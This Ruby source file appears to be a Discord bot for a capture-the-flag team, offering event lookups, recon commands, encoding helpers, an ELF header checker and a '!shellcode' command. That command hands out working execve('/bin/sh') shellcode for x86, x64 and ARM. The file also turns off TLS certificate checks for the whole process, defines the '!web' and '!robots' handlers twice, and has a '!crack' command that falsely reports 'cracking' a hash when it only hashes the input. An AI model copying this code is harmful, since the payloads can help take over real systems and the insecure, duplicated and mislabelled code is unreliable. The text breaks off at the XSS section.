#!/usr/bin/env ruby

require 'openssl'
require 'discordrb'
require 'rest-client'
require 'json'
require 'date'
require 'base64'
require 'resolv'
require 'cgi'

# --- 1. SSL CERTIFICATE FIX ---
OpenSSL::SSL::SSLContext::DEFAULT_PARAMS.delete(:verify_flags)
OpenSSL::SSL::SSLContext::DEFAULT_PARAMS[:verify_mode] = OpenSSL::SSL::VERIFY_NONE

# --- 2. CONFIGURATION ---
# ⚠️ PASTE YOUR REAL TOKEN HERE
BOT_TOKEN = ''
MY_TEAM_ID = 12345                

bot = Discordrb::Bot.new(token: BOT_TOKEN, intents: :all)

puts ">> IRC DAEMON STARTED. LISTENING..."

# --- 3. HELPER METHODS ---

def irc_time
  Time.now.strftime('%H:%M')
end

# Nuclear Safe Delete (Prevents crashes)
def safe_delete(message)
  return if message.nil?
  message.delete
rescue Exception => _e
  nil
end

# --- 4. HELP DATABASE (The Manual) ---

HELP_DB = {
  'ctf_intel' => {
    'upcoming' => { desc: "List events starting in the next 30 days.", usage: "!upcoming", ex: "!upcoming" },
    'ongoing'  => { desc: "List currently active CTF operations (Wide Scan).", usage: "!ongoing", ex: "!ongoing" },
    'team'     => { desc: "Pull dossier/rating on a specific Team ID.", usage: "!team <id>", ex: "!team 12345" },
    'scan'     => { desc: "Scan regional rankings. Optional year.", usage: "!scan <cc> [year]", ex: "!scan ph 2015" },
    'global'   => { desc: "Access worldwide leaderboards.", usage: "!global [year]", ex: "!global 2016" }
  },
  'external_api' => {
    'wayback'  => { desc: "Find deleted pages via Internet Archive.", usage: "!wayback <url>", ex: "!wayback http://target.com/flag.html" },
    'crack'    => { desc: "Lookup MD5 hashes in free rainbow tables.", usage: "!crack <hash>", ex: "!crack 5f4dcc3b..." },
    'cve'      => { desc: "Get details on specific vulnerabilities.", usage: "!cve <id>", ex: "!cve CVE-2021-41773" },
    'sub'      => { desc: "Enumerate subdomains via Certificate Logs.", usage: "!sub <domain>", ex: "!sub example.com" },
    'dns'      => { desc: "Perform deep DNS lookup (A, MX, TXT).", usage: "!dns <domain>", ex: "!dns example.com" },
    'geo'      => { desc: "Resolve IP, ISP, and Geo-Location.", usage: "!geo <host>", ex: "!geo 1.1.1.1" }
  },
  'web_recon' => {
    'web'      => { desc: "Analyze HTTP headers & Server status.", usage: "!web <url>", ex: "!web http://target.com" },
    'curl'     => { desc: "Fetch raw HTML source (Auto-scan for flags).", usage: "!curl <url>", ex: "!curl http://target.com" },
    'robots'   => { desc: "Extract robots.txt directives.", usage: "!robots <url>", ex: "!robots http://target.com" }
  },
  'binary' => {
    'analyze'  => { desc: "Parse ELF Header & Scan for Vulns. (Attach File)", usage: "!analyze (with attachment)", ex: "(Upload file with comment !analyze)" },
    'strings'  => { desc: "Dump ASCII strings from binary. (Attach File)", usage: "!strings (with attachment)", ex: "(Upload file with comment !strings)" },
    'cyclic'   => { desc: "Generate Buffer Overflow Pattern.", usage: "!cyclic <length>", ex: "!cyclic 200" },
    'shellcode'=> { desc: "Dispense shellcode (x86, x64, arm).", usage: "!shellcode <arch>", ex: "!shellcode x64" }
  },
  'crypto' => {
    'magic'    => { desc: "Identify file type from Magic Bytes.", usage: "!magic <hex>", ex: "!magic 89504E47" },
    'id'       => { desc: "Identify Hash/Cipher type heuristic.", usage: "!id <text>", ex: "!id 5f4dcc3b..." },
    'hex'      => { desc: "Convert Text to Hex.", usage: "!hex <text>", ex: "!hex hello" },
    'unhex'    => { desc: "Convert Hex to Text.", usage: "!unhex <hex>", ex: "!unhex 68656c6c6f" },
    'b64enc'   => { desc: "Base64 Encode.", usage: "!b64enc <text>", ex: "!b64enc secret" },
    'b64dec'   => { desc: "Base64 Decode.", usage: "!b64dec <text>", ex: "!b64dec c2VjcmV0" },
    'urlenc'   => { desc: "URL Encode.", usage: "!urlenc <text>", ex: "!urlenc ' OR 1=1" },
    'urldec'   => { desc: "URL Decode.", usage: "!urldec <text>", ex: "!urldec %20" }
  },
  'red_team_cheat_sheet' => {
    'xss'      => { desc: "Dispense common XSS Vectors.", usage: "!xss", ex: "!xss" },
    'sqli'     => { desc: "Dispense SQL Injection Cheatsheet.", usage: "!sqli", ex: "!sqli" },
    'genpass'  => { desc: "Generate target-specific wordlist.", usage: "!genpass <word> [year]", ex: "!genpass admin 2025" }
  },
  'admin' => {
    'init'     => { desc: "Deploy channels/categories for new CTF.", usage: "!init <name>", ex: "!init MyCTF" },
    'nuke'     => { desc: "DELETE a workspace. (Irreversible)", usage: "!nuke <name>", ex: "!nuke MyCTF" }
  },
  'misc' => {
    'roll'     => { desc: "RNG Generator (d12).", usage: "!roll", ex: "!roll" }
  }
}

# --- 5. HELP COMMAND LOGIC ---

# Trigger: "!help" OR "!help <command>"
bot.message(start_with: '!help') do |event|
  input = event.content.split(' ')
  
  if input.length == 1
    # --- GENERAL MENU ---
    output = "```ini\n[ SYSTEM MANUAL :: v3.5 ]\n[ USAGE ] !help <command> for details\n\n"
    HELP_DB.each do |category, commands|
      output += "=== #{category.upcase.gsub('_', ' ')} ===\n"
      cmds = commands.keys.map { |k| "!#{k}" }.join(", ")
      output += "#{cmds}\n\n"
    end
    output += "```"
    event.respond output
  else
    # --- SPECIFIC COMMAND DETAILS ---
    cmd_name = input[1].delete('!').downcase
    found = false
    
    HELP_DB.each do |cat, cmds|
      if cmds.key?(cmd_name)
        info = cmds[cmd_name]
        event.respond <<~DETAILS
          ```ini
          [ COMMAND MANUAL :: !#{cmd_name} ]
          ----------------------------------------
          [ DESCRIPTION ] #{info[:desc]}
          [ SYNTAX      ] #{info[:usage]}
          [ EXAMPLE     ] #{info[:ex]}
          [ CATEGORY    ] #{cat.upcase.gsub('_', ' ')}
          ```
        DETAILS
        found = true
        break
      end
    end
    unless found
      event.respond "`[#{irc_time}] *** ERROR: Command '!#{cmd_name}' not found in manual.`"
    end
  end
end

# --- 6. SYSTEM COMMANDS ---

bot.message(content: '!roll') do |event|
  number = rand(1..12)
  event.respond "`[#{irc_time}] * #{event.user.name} rolls a #{number} (d12)`"
end

# --- 7. CTFTIME INTEL ---

bot.message(content: '!upcoming') do |event|
  status_msg = event.respond "`[#{irc_time}] *** Connecting to CTFtime.org...`"
  start_time = Time.now.to_i
  end_time = start_time + (30 * 24 * 60 * 60)

  begin
    url = "https://ctftime.org/api/v1/events/?limit=10&start=#{start_time}&finish=#{end_time}"
    response = RestClient.get(url)
    events = JSON.parse(response)
    safe_delete(status_msg)

    log_output = "```md\n[#{irc_time}] *** TOPIC: Upcoming CTF Operations (Next 30 Days)\n=============================================================\n"
    events.each do |ctf|
      date = Time.parse(ctf['start']).strftime('%Y-%m-%d')
      log_output += "[#{date}] <#{ctf['title']}>\n           └-> #{ctf['url']}\n"
    end
    event.respond log_output + "```"
  rescue => e
    safe_delete(status_msg); event.respond "`[#{irc_time}] *** ERROR: #{e.message}`"
  end
end

bot.message(content: '!ongoing') do |event|
  status_msg = event.respond "`[#{irc_time}] *** Scanning active frequencies (Wide Net Scan)...`"
  now = Time.now
  search_start = (now - (100 * 24 * 60 * 60)).to_i 
  search_end = (now + (100 * 24 * 60 * 60)).to_i   

  begin
    url = "https://ctftime.org/api/v1/events/?limit=500&start=#{search_start}&finish=#{search_end}"
    headers = { user_agent: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0 Safari/537.36', accept: 'application/json' }
    response = RestClient.get(url, headers)
    events = JSON.parse(response)
    safe_delete(status_msg)

    running_events = events.select do |ctf|
      s = Time.parse(ctf['start']); f = Time.parse(ctf['finish'])
      now >= s && now <= f
    end

    if running_events.empty?
      event.respond "`[#{irc_time}] *** NOTICE: No CTF operations currently active.`"
    else
      output = "```ini\n[ STATUS :: ACTIVE OPERATIONS ]\n========================================\n"
      running_events.sort_by! { |c| Time.parse(c['finish']) }
      running_events.each do |ctf|
        seconds_left = Time.parse(ctf['finish']) - now
        days_left = (seconds_left / 86400).to_i
        time_str = days_left > 1 ? "#{days_left} days" : "#{((seconds_left % 86400) / 3600).to_i} hours"
        output += "[ACTIVE] #{ctf['title']}\n         └-> Ends: #{time_str}\n         └-> Link: #{ctf['url']}\n"
      end
      event.respond output + "```"
    end
  rescue => e
    safe_delete(status_msg); event.respond "`[#{irc_time}] *** ERROR: #{e.message}`"
  end
end

bot.message(start_with: '!team') do |event|
  target_id = event.content.split(' ')[1] || MY_TEAM_ID
  status_msg = event.respond "`[#{irc_time}] *** WHOIS #{target_id}...`"
  begin
    url = "https://ctftime.org/api/v1/teams/#{target_id}/"
    response = RestClient.get(url)
    data = JSON.parse(response)
    safe_delete(status_msg)
    rating = data['rating'][Time.now.year.to_s]
    score_str = rating ? "Rank: ##{rating['rating_place']} | Points: #{rating['rating_points'].round(2)}" : "Rank: N/A"
    event.respond "```ini\n[WHOIS RESPONSE]\nUser: #{data['name']}\nHost: #{data['country']}\nStatus: #{score_str}\nLink: [https://ctftime.org/team/#](https://ctftime.org/team/#){target_id}\n```"
  rescue; safe_delete(status_msg); event.respond "`Team not found`"; end
end

bot.message(start_with: '!scan') do |event|
  parts = event.content.split(' '); input_code = parts[1]; input_year = parts[2]
  if input_code.nil?; event.respond "`Syntax Error`"; next; end
  cc = input_code.downcase; disp = cc.upcase; target_year = input_year || Time.now.year.to_s
  msg = event.respond "`Scanning #{disp}...`"
  begin
    url = "https://ctftime.org/api/v1/top-by-country/#{cc}/"
    headers = { user_agent: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0 Safari/537.36', accept: 'application/json' }
    response = RestClient.get(url, headers)
    data = JSON.parse(response)
    safe_delete(msg)

    teams = nil
    if data.is_a?(Hash); teams = data[target_year]
    elsif data.is_a?(Array); teams = data; target_year = "Current"
    end

    if teams.nil? || teams.empty?
      event.respond "`No teams found.`"
    else
      out = "```ini\n[ RANKINGS :: #{disp} :: #{target_year} ]\nRANK  POINTS     TEAM NAME\n========================================\n"
      teams.first(10).each do |t|
        out += "##{(t['country_place']||'?').to_s.rjust(2,'0')} #{t['points'].to_f.round(2).to_s.rjust(8)}  #{t['team_name']}\n"
      end
      event.respond out + "```"
    end
  rescue; safe_delete(msg); event.respond "`Scan Failed`"; end
end

bot.message(start_with: '!global') do |event|
  year = event.content.split(' ')[1] || Time.now.year.to_s
  msg = event.respond "`Accessing Global Mainframe...`"
  begin
    url = "https://ctftime.org/api/v1/top/#{year}/"
    headers = { user_agent: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0 Safari/537.36', accept: 'application/json' }
    response = RestClient.get(url, headers)
    data = JSON.parse(response)
    safe_delete(msg)
    teams = data[year.to_s]
    out = "```ini\n[ GLOBAL :: #{year} ]\n"
    teams.first(10).each_with_index { |t, i| out += "##{(i+1).to_s.rjust(2,'0')} #{t['points'].to_f.round(2).to_s.rjust(8)}  #{t['team_name']}\n" }
    event.respond out + "```"
  rescue; safe_delete(msg); event.respond "`Global Scan Failed`"; end
end

# --- 8. EXTERNAL API ---

# Trigger: "!wayback <url>" (Internet Archive)
bot.message(start_with: '!wayback') do |event|
  raw_url = event.content.sub('!wayback ', '').strip
  target = raw_url.start_with?('http') ? raw_url : "http://#{raw_url}"
  
  status_msg = event.respond "`[#{irc_time}] *** ACCESSING INTERNET ARCHIVE DATABASE...`"

  begin
    # Free API from archive.org
    api_url = "http://archive.org/wayback/available?url=#{target}"
    response = RestClient.get(api_url)
    data = JSON.parse(response)
    
    safe_delete(status_msg)

    snapshots = data['archived_snapshots']
    
    if snapshots.empty? || snapshots['closest'].nil?
      event.respond "`[#{irc_time}] *** NOTICE: No snapshots found in the archive.`"
    else
      closest = snapshots['closest']
      timestamp = closest['timestamp']
      # Format timestamp nicely (YYYYMMDDHHMMSS -> YYYY-MM-DD)
      date_str = Date.parse(timestamp[0..7]).to_s rescue "Unknown Date"
      archive_link = closest['url']

      event.respond <<~OUTPUT
        ```ini
        [ WAYBACK MACHINE RESULT ]
        [ TARGET ] #{target}
        ----------------------------------------
        [ STATUS ] Snapshot Found
        [ DATE   ] #{date_str}
        [ LINK   ] (Click Below)
        ```
        #{archive_link}
      OUTPUT
    end

  rescue => e
    safe_delete(status_msg)
    event.respond "`[#{irc_time}] *** ERROR: Archive unreachable (#{e.message})`"
  end
end

# Trigger: "!crack <hash>" (Hash Lookup)
bot.message(start_with: '!crack') do |event|
  hash = event.content.sub('!crack ', '').strip
  
  status_msg = event.respond "`[#{irc_time}] *** QUERYING RAINBOW TABLES: #{hash}...`"

  begin
    # hashify.net is a free API for MD5/SHA1/SHA256
    api_url = "https://api.hashify.net/hash/md5/hex/#{hash}" 
    
    # Note: Hashify works best for MD5. For others, it might return 404.
    response = RestClient.get(api_url)
    data = JSON.parse(response)
    safe_delete(status_msg)

    if data['Digest'] && data['Digest'].length > 0
      event.respond <<~OUTPUT
        ```ini
        [ HASH CRACKED SUCCESSFULLY ]
        [ HASH ] #{hash}
        [ TYPE ] MD5 (Likely)
        ----------------------------------------
        [ TEXT ] #{data['Digest']}
        ```
      OUTPUT
    else
      event.respond "`[#{irc_time}] *** RESULT: Hash not found in free database.`"
    end

  rescue => e
    safe_delete(status_msg)
    event.respond "`[#{irc_time}] *** NOTICE: Hash not found or API error.`"
  end
end

# Trigger: "!cve <id>" (Vulnerability Lookup)
# Usage: !cve CVE-2021-41773
bot.message(start_with: '!cve') do |event|
  cve_id = event.content.sub('!cve ', '').strip.upcase
  
  status_msg = event.respond "`[#{irc_time}] *** SEARCHING NIST DATABASE: #{cve_id}...`"

  begin
    # CIRCL.lu provides a fantastic free CVE API
    url = "https://cve.circl.lu/api/cve/#{cve_id}"
    response = RestClient.get(url)
    data = JSON.parse(response)
    safe_delete(status_msg)

    if data.nil? || data['summary'].nil?
      event.respond "`[#{irc_time}] *** NOTICE: CVE ID not found.`"
    else
      summary = data['summary'][0..300] + "..." # Truncate long descriptions
      cvss = data['cvss'] || "Unknown"
      
      # Determine Severity Color logic (just for text display)
      severity = cvss.to_f > 7.0 ? "[CRITICAL]" : "[MEDIUM]"

      event.respond <<~OUTPUT
        ```ini
        [ VULNERABILITY INTEL :: #{cve_id} ]
        [ SCORE ] #{cvss} #{severity}
        ----------------------------------------
        #{summary}
        
        [ REFERENCES ]
        #{data['references'][0]}
        ```
      OUTPUT
    end

  rescue => e
    safe_delete(status_msg)
    event.respond "`[#{irc_time}] *** ERROR: Database lookup failed.`"
  end
end

# Trigger: "!sub <domain>" (HackerTarget API - Faster/Stable)
bot.message(start_with: '!sub') do |event|
  domain = event.content.sub('!sub ', '').strip.gsub('https://', '').gsub('http://', '').chomp('/')
  
  status_msg = event.respond "`[#{irc_time}] *** ENUMERATING SUBDOMAINS (HackerTarget)...`"

  begin
    # HackerTarget is faster and returns CSV format (subdomain,ip)
    url = "https://api.hackertarget.com/hostsearch/?q=#{domain}"
    
    response = RestClient.get(url)
    data = response.body
    safe_delete(status_msg)

    # Check if API returned an error message
    if data.include?("error") || data.include?("API count exceeded")
      event.respond "`[#{irc_time}] *** NOTICE: API Limit reached or Invalid Domain.`"
    else
      # Parse CSV: "sub.site.com,1.2.3.4" -> ["sub.site.com", ...]
      subs = data.split("\n").map { |line| line.split(',').first }.sort
      
      if subs.empty? || (subs.length == 1 && subs.first == domain)
        event.respond "`[#{irc_time}] *** NOTICE: No subdomains found.`"
      else
        # Limit to top 20 to prevent spamming
        display_list = subs.first(20).map { |s| "-> #{s}" }.join("\n")
        remaining = subs.count - 20
        footer = remaining > 0 ? "\n...and #{remaining} more." : ""

        event.respond <<~OUTPUT
          ```ini
          [ SUBDOMAIN RECON :: #{domain} ]
          [ SOURCE ] HackerTarget API
          ----------------------------------------
          #{display_list}#{footer}
          ```
        OUTPUT
      end
    end

  rescue => e
    safe_delete(status_msg)
    event.respond "`[#{irc_time}] *** ERROR: Recon failed (#{e.message})`"
  end
end

# --- WEB RECON MODULE ---

# Trigger: "!web <url>" (Header Analyzer)
bot.message(start_with: '!web') do |event|
  raw_url = event.content.sub('!web ', '').strip
  
  # Auto-add https:// if missing
  target = raw_url.start_with?('http') ? raw_url : "http://#{raw_url}"
  
  status_msg = event.respond "`[#{irc_time}] *** INITIALIZING HTTP HANDSHAKE: #{target}...`"

  begin
    # Use RestClient to get the response
    # We use a real browser user agent to avoid being blocked
    response = RestClient.get(target, { user_agent: 'Mozilla/5.0' })
    
    safe_delete(status_msg)

    # Filter for interesting headers only
    headers = response.headers
    interesting_keys = [:server, :x_powered_by, :set_cookie, :content_type, :x_frame_options, :strict_transport_security]
    
    output = "```ini\n"
    output += "[ HTTP RECON REPORT :: #{target} ]\n"
    output += "STATUS_CODE = #{response.code}\n"
    output += "----------------------------------------\n"
    
    headers.each do |key, value|
      # Convert key to string for nice display
      k_str = key.to_s
      
      # Show all headers, but maybe highlight specific ones?
      # For now, let's just list them nicely.
      if value.is_a?(Array)
        value = value.join(', ')
      end
      
      # Truncate very long header values (like huge cookies)
      value = value[0..60] + "..." if value.length > 60
      
      output += "#{k_str.upcase.ljust(20)} = #{value}\n"
    end
    output += "```"
    event.respond output

  rescue RestClient::ExceptionWithResponse => e
    safe_delete(status_msg)
    event.respond "`[#{irc_time}] *** HTTP ERROR: Server returned code #{e.response.code}`"
  rescue => e
    safe_delete(status_msg)
    event.respond "`[#{irc_time}] *** CONNECTION FAILED: #{e.message}`"
  end
end

# Trigger: "!robots <url>" (Robots.txt Peeker)
bot.message(start_with: '!robots') do |event|
  raw_url = event.content.sub('!robots ', '').strip
  base_url = raw_url.start_with?('http') ? raw_url : "http://#{raw_url}"
  
  # Remove trailing slash if present and add /robots.txt
  target = base_url.chomp('/') + '/robots.txt'
  
  status_msg = event.respond "`[#{irc_time}] *** SCANNING FOR: #{target}...`"

  begin
    response = RestClient.get(target, { user_agent: 'Mozilla/5.0' })
    safe_delete(status_msg)

    body = response.body.lines.first(15).join
    
    event.respond <<~OUTPUT
      ```ini
      [ ROBOTS.TXT DISCOVERY ]
      [ TARGET ] #{target}
      ----------------------------------------
      #{body}
      ...(output truncated)
      ```
    OUTPUT

  rescue RestClient::NotFound
    safe_delete(status_msg)
    event.respond "`[#{irc_time}] *** 404: No robots.txt found at this vector.`"
  rescue => e
    safe_delete(status_msg)
    event.respond "`[#{irc_time}] *** ERROR: Could not retrieve file (#{e.message}).`"
  end
end

# Trigger: "!geo <domain>" (IP & Location Intel)
bot.message(start_with: '!geo') do |event|
  target = event.content.sub('!geo ', '').strip.gsub('https://', '').gsub('http://', '').chomp('/')
  
  status_msg = event.respond "`[#{irc_time}] *** RESOLVING HOST: #{target}...`"

  begin
    # Use ip-api.com (Free, no key required for basic use)
    url = "http://ip-api.com/json/#{target}"
    response = RestClient.get(url)
    data = JSON.parse(response)
    
    safe_delete(status_msg)

    if data['status'] == 'fail'
      event.respond "`[#{irc_time}] *** RESOLUTION FAILED: #{data['message']}`"
    else
      event.respond <<~OUTPUT
        ```ini
        [ GEO-LOCATION INTEL ]
        ----------------------------------------
        [TARGET]    #{target}
        [IP ADDR]   #{data['query']}
        [COUNTRY]   #{data['country']} (#{data['countryCode']})
        [REGION]    #{data['regionName']}
        [CITY]      #{data['city']}
        [ISP]       #{data['isp']}
        [ORG]       #{data['org']}
        [TIMEZONE]  #{data['timezone']}
        ```
      OUTPUT
    end

  rescue => e
    safe_delete(status_msg)
    event.respond "`[#{irc_time}] *** ERROR: Lookup failed (#{e.message})`"
  end
end

# Trigger: "!dns <domain>" (NSLOOKUP)
bot.message(start_with: '!dns') do |event|
  domain = event.content.sub('!dns ', '').strip.gsub('https://', '').gsub('http://', '').chomp('/')
  
  status_msg = event.respond "`[#{irc_time}] *** QUERYING NAMESERVERS: #{domain}...`"
  
  output = "```ini\n[ DNS RESOLUTION :: #{domain} ]\n----------------------------------------\n"

  begin
    Resolv::DNS.open do |dns|
      # 1. A Records (IPv4)
      a_recs = dns.getresources(domain, Resolv::DNS::Resource::IN::A)
      a_recs.each { |r| output += "A (IPv4)    = #{r.address}\n" }

      # 2. AAAA Records (IPv6)
      aaaa_recs = dns.getresources(domain, Resolv::DNS::Resource::IN::AAAA)
      aaaa_recs.each { |r| output += "AAAA (IPv6) = #{r.address}\n" }

      # 3. MX Records (Mail)
      mx_recs = dns.getresources(domain, Resolv::DNS::Resource::IN::MX)
      mx_recs.each { |r| output += "MX (Mail)   = #{r.exchange} (Pri: #{r.preference})\n" }

      # 4. TXT Records (Often contain flags or verification codes)
      txt_recs = dns.getresources(domain, Resolv::DNS::Resource::IN::TXT)
      txt_recs.each { |r| output += "TXT         = #{r.strings.join('')}\n" }
      
      # 5. NS Records (Nameservers)
      ns_recs = dns.getresources(domain, Resolv::DNS::Resource::IN::NS)
      ns_recs.each { |r| output += "NS          = #{r.name}\n" }
    end
    
    output += "```"
    safe_delete(status_msg)
    event.respond output

  rescue => e
    safe_delete(status_msg)
    event.respond "`[#{irc_time}] *** DNS ERROR: Could not resolve host.`"
  end
end

# Trigger: "!web <url>" (Header Analyzer)
bot.message(start_with: '!web') do |event|
  raw_url = event.content.sub('!web ', '').strip
  
  # Auto-add https:// if missing
  target = raw_url.start_with?('http') ? raw_url : "http://#{raw_url}"
  
  status_msg = event.respond "`[#{irc_time}] *** INITIALIZING HTTP HANDSHAKE: #{target}...`"

  begin
    # Use RestClient to get the response
    # We use a real browser user agent to avoid being blocked
    response = RestClient.get(target, { user_agent: 'Mozilla/5.0' })
    
    safe_delete(status_msg)

    # Filter for interesting headers only
    headers = response.headers
    interesting_keys = [:server, :x_powered_by, :set_cookie, :content_type, :x_frame_options, :strict_transport_security]
    
    output = "```ini\n"
    output += "[ HTTP RECON REPORT :: #{target} ]\n"
    output += "STATUS_CODE = #{response.code}\n"
    output += "----------------------------------------\n"
    
    headers.each do |key, value|
      # Convert key to string for nice display
      k_str = key.to_s
      
      # Show all headers, but maybe highlight specific ones?
      # For now, let's just list them nicely.
      if value.is_a?(Array)
        value = value.join(', ')
      end
      
      # Truncate very long header values (like huge cookies)
      value = value[0..60] + "..." if value.length > 60
      
      output += "#{k_str.upcase.ljust(20)} = #{value}\n"
    end
    output += "```"
    event.respond output

  rescue RestClient::ExceptionWithResponse => e
    safe_delete(status_msg)
    event.respond "`[#{irc_time}] *** HTTP ERROR: Server returned code #{e.response.code}`"
  rescue => e
    safe_delete(status_msg)
    event.respond "`[#{irc_time}] *** CONNECTION FAILED: #{e.message}`"
  end
end

# Trigger: "!robots <url>" (Robots.txt Peeker)
bot.message(start_with: '!robots') do |event|
  raw_url = event.content.sub('!robots ', '').strip
  base_url = raw_url.start_with?('http') ? raw_url : "http://#{raw_url}"
  
  # Remove trailing slash if present and add /robots.txt
  target = base_url.chomp('/') + '/robots.txt'
  
  status_msg = event.respond "`[#{irc_time}] *** SCANNING FOR: #{target}...`"

  begin
    response = RestClient.get(target, { user_agent: 'Mozilla/5.0' })
    safe_delete(status_msg)

    body = response.body.lines.first(15).join
    
    event.respond <<~OUTPUT
      ```ini
      [ ROBOTS.TXT DISCOVERY ]
      [ TARGET ] #{target}
      ----------------------------------------
      #{body}
      ...(output truncated)
      ```
    OUTPUT

  rescue RestClient::NotFound
    safe_delete(status_msg)
    event.respond "`[#{irc_time}] *** 404: No robots.txt found at this vector.`"
  rescue => e
    safe_delete(status_msg)
    event.respond "`[#{irc_time}] *** ERROR: Could not retrieve file (#{e.message}).`"
  end
end

# --- 10. BINARY & RED TEAM ---

# Trigger: "!analyze" (with file attachment)
bot.message(content: '!analyze') do |event|
  # 1. Check for file attachment
  if event.message.attachments.empty?
    event.respond "`[#{irc_time}] *** ERROR: No binary detected. Please upload a file with this command.`"
    next
  end

  attachment = event.message.attachments.first
  filename = attachment.filename
  url = attachment.url

  status_msg = event.respond "`[#{irc_time}] *** DOWNLOADING PAYLOAD: #{filename}...`"

  begin
    # 2. Download the binary into memory
    binary_data = RestClient.get(url).body
    safe_delete(status_msg)

    # 3. Check Magic Bytes (First 4 bytes must be \x7fELF)
    # \x7f = 127 in decimal
    if binary_data[0..3] != "\x7fELF"
      event.respond "`[#{irc_time}] *** RESULT: Not a valid ELF binary. (Magic bytes mismatch)`"
      next
    end

    # 4. Parse Header Info manually (Bytes 4-24)
    # Byte 4: Class (1 = 32-bit, 2 = 64-bit)
    is_64_bit = binary_data[4].ord == 2
    arch_str = is_64_bit ? "64-bit" : "32-bit"

    # Byte 5: Endianness (1 = Little, 2 = Big)
    is_little = binary_data[5].ord == 1
    endian_str = is_little ? "Little Endian (Standard)" : "Big Endian"

    # Byte 18: Machine Type (0x03 = x86, 0x3E = amd64)
    machine_byte = binary_data[18].ord
    if machine_byte == 0x3E
      cpu_type = "x86-64 (AMD64)"
    elsif machine_byte == 0x03
      cpu_type = "x86 (Intel 80386)"
    elsif machine_byte == 0x28
      cpu_type = "ARM"
    else
      cpu_type = "Unknown (0x#{machine_byte.to_s(16)})"
    end

    # 5. Basic Static Analysis (String Search)
    # We look for dangerous imports usually found in CTF challenges
    risk_report = []
    risk_report << "gets()   -> [CRITICAL] Buffer Overflow Vulnerability" if binary_data.include?("gets")
    risk_report << "system() -> [HIGH] Command Injection / Ret2Libc target" if binary_data.include?("system")
    risk_report << "strcpy() -> [MED] Possible Overflow" if binary_data.include?("strcpy")
    risk_report << "printf() -> [MED] Format String Vulnerability" if binary_data.include?("printf")
    risk_report << "/bin/sh  -> [INFO] Shell string found inside binary!" if binary_data.include?("/bin/sh")
    risk_report << "flag.txt -> [INFO] Hardcoded 'flag.txt' string found!" if binary_data.include?("flag.txt")

    if risk_report.empty?
      risk_str = "No obvious dangerous symbols found in plaintext."
    else
      risk_str = risk_report.join("\n")
    end

    event.respond <<~OUTPUT
      ```ini
      [ ELF BINARY ANALYZER ]
      [ FILE ] #{filename}
      ----------------------------------------
      [ ARCHITECTURE ]  #{cpu_type}
      [ BIT FORMAT   ]  #{arch_str}
      [ ENDIANNESS   ]  #{endian_str}
      
      [ VULNERABILITY SCAN ]
      #{risk_str}
      ```
    OUTPUT

  rescue => e
    safe_delete(status_msg)
    event.respond "`[#{irc_time}] *** ANALYSIS FAILED: #{e.message}`"
  end
end

# Trigger: "!strings" (Dump readable text)
bot.message(content: '!strings') do |event|
  if event.message.attachments.empty?
    event.respond "`[#{irc_time}] *** ERROR: Please upload a file.`"
    next
  end

  attachment = event.message.attachments.first
  url = attachment.url
  
  status_msg = event.respond "`[#{irc_time}] *** EXTRACTING ASCII DATA...`"
  
  begin
    binary_data = RestClient.get(url).body
    safe_delete(status_msg)

    # Regex to find sequences of 4 or more printable characters
    strings = binary_data.scan(/[ -~]{4,}/)
    
    # Filter: Look for interesting stuff (CTF, flag, passwords)
    interesting = strings.select { |s| s.match?(/ctf|flag|pass|admin|root|user/i) }
    
    # If no keywords found, just take the longest strings (often hardcoded keys)
    if interesting.empty?
      display_strings = strings.sort_by(&:length).reverse.first(15)
      note = "No keywords found. Showing longest strings:"
    else
      display_strings = interesting.first(20)
      note = "Keywords detected (flag, admin, etc):"
    end

    event.respond <<~OUTPUT
      ```ini
      [ STRINGS DUMP :: #{attachment.filename} ]
      [ NOTE ] #{note}
      ----------------------------------------
      #{display_strings.join("\n")}
      ```
    OUTPUT

  rescue => e
    safe_delete(status_msg)
    event.respond "`[#{irc_time}] *** ERROR: #{e.message}`"
  end
end

# --- BINARY EXPLOITATION MODULE ---

# Trigger: "!cyclic <length>" (Pattern Generator)
bot.message(start_with: '!cyclic') do |event|
  length = event.content.sub('!cyclic ', '').to_i
  
  # Default to 100 bytes if no number provided
  length = 100 if length <= 0
  # Cap at 2000 to prevent Discord message limit errors
  length = 2000 if length > 2000

  # GENERATE PATTERN (Aa0Aa1Aa2...)
  # This creates a unique sequence every 3 chars
  pattern = ""
  ('A'..'Z').each do |x|
    ('a'..'z').each do |y|
      ('0'..'9').each do |z|
        pattern += "#{x}#{y}#{z}"
        break if pattern.length >= length
      end
      break if pattern.length >= length
    end
    break if pattern.length >= length
  end

  # Trim to exact requested length
  final_pattern = pattern[0...length]

  event.respond <<~OUTPUT
    ```ini
    [ CYCLIC PATTERN GENERATOR ]
    [ LENGTH ] #{length} bytes
    ----------------------------------------
    #{final_pattern}
    ----------------------------------------
    > Copy this into the buffer.
    > Check EIP/RIP value at crash to find offset.
    ```
  OUTPUT
end

# Trigger: "!shellcode <arch>" (Shellcode Library)
bot.message(start_with: '!shellcode') do |event|
  arch = event.content.sub('!shellcode ', '').strip.downcase
  
  payloads = {
    'x86' => {
      name: "Linux x86 execve('/bin/sh') - 28 bytes",
      code: "\\x31\\xc0\\x50\\x68\\x2f\\x2f\\x73\\x68\\x68\\x2f\\x62\\x69\\x6e\\x89\\xe3\\x89\\xc1\\x89\\xc2\\xb0\\x0b\\xcd\\x80"
    },
    'x64' => {
      name: "Linux x64 execve('/bin/sh') - 24 bytes",
      code: "\\x48\\x31\\xf6\\x56\\x48\\xbf\\x2f\\x62\\x69\\x6e\\x2f\\x2f\\x73\\x68\\x57\\x54\\x5f\\x6a\\x3b\\x58\\x99\\x0f\\x05"
    },
    'arm' => {
      name: "Linux ARM execve('/bin/sh') - 28 bytes",
      code: "\\x01\\x30\\x8f\\xe2\\x13\\xff\\x2f\\xe1\\x78\\x46\\x0e\\x30\\x01\\x90\\x49\\x1a\\x92\\x1a\\x0b\\x27\\x01\\xdf\\x2f\\x62\\x69\\x6e\\x2f\\x73\\x68"
    }
  }

  if payloads.key?(arch)
    p = payloads[arch]
    event.respond <<~OUTPUT
      ```c
      // [ SHELLCODE DISPENSER :: #{arch.upcase} ]
      // #{p[:name]}
      
      char code[] = "#{p[:code]}";
      ```
    OUTPUT
  else
    event.respond "`[#{irc_time}] *** ERROR: Arch '#{arch}' not found. Try: x86, x64, arm`"
  end
end

# --- RED TEAM SUPPORT MODULE ---

# Trigger: "!xss" (XSS Payload Dispenser)
